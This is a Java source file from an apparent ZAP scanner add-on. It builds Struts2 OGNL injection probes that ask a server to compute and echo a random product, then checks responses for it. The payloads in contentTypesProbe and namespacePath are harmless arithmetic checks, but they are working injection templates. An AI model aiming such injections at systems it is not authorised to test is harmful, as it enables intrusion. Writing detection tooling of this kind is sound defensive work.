/*
 * CrimsonRules - Additional Active Scan Rules for ZAP.
 *
 * Renico Koen / Crimson Wall / 2026
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
package com.crimsonwall.crimsonrules.support;

import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.Locale;
import org.parosproxy.paros.network.HttpMessage;

/** Payloads and detection helpers for Struts2 OGNL vulnerabilities. */
public final class StrutsSupport {

    public record ProductProbe(int x, int y, String product, String contentTypes) {}

    private StrutsSupport() {}

    public static ProductProbe contentTypesProbe() {
        int x = Support.randomInt(1000, 9999);
        int y = Support.randomInt(1000, 9999);
        String product = Integer.toString(x * y);
        String header = "X-CrimsonRules-" + Support.randomString(6);
        String payload =
                "${#context[\"com.opensymphony.xwork2.dispatcher.HttpServletResponse\"].addHeader(\""
                        + header
                        + "\","
                        + x
                        + "*"
                        + y
                        + ")}.multipart/form-data";
        String alt =
                "%{(#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('"
                        + header
                        + "',"
                        + x
                        + "*"
                        + y
                        + "))}.multipart/form-data";
        return new ProductProbe(x, y, product, payload + "\n" + alt + "\n" + header);
    }

    public static String[] contentTypePayloads(ProductProbe probe) {
        String[] parts = probe.contentTypes().split("\n");
        return new String[] {parts[0], parts[1]};
    }

    public static boolean containsProduct(HttpMessage baseline, HttpMessage attack, String product) {
        if (attack == null || product == null || product.isEmpty()) {
            return false;
        }
        String expected = product;
        // Guard against a baseline page that happens to contain the same random product.
        if (Support.fullResponse(baseline).contains(expected)) {
            return false;
        }
        return Support.headersAndStatus(attack).contains(expected);
    }

    public static String namespacePath(String originalPath, int x, int y) {
        String path = originalPath == null || originalPath.isEmpty() ? "/" : originalPath;
        int lastSlash = path.lastIndexOf('/');
        if (lastSlash < 0) {
            lastSlash = 0;
        }
        String attack =
                "/$%7B(" + x + "*" + y + ")%7D";
        return path.substring(0, lastSlash) + attack + path.substring(lastSlash);
    }

    public static String encodeQueryValue(String value) {
        return URLEncoder.encode(value, StandardCharsets.UTF_8);
    }

    public static String product(int x, int y) {
        return Integer.toString(x * y);
    }

    public static boolean isActionLikePath(String path) {
        if (path == null || path.isEmpty()) {
            return false;
        }
        String lower = path.toLowerCase(Locale.ROOT);
        return lower.endsWith(".action")
                || lower.endsWith(".do")
                || lower.endsWith(".jsp")
                || lower.contains(".action/");
    }
}
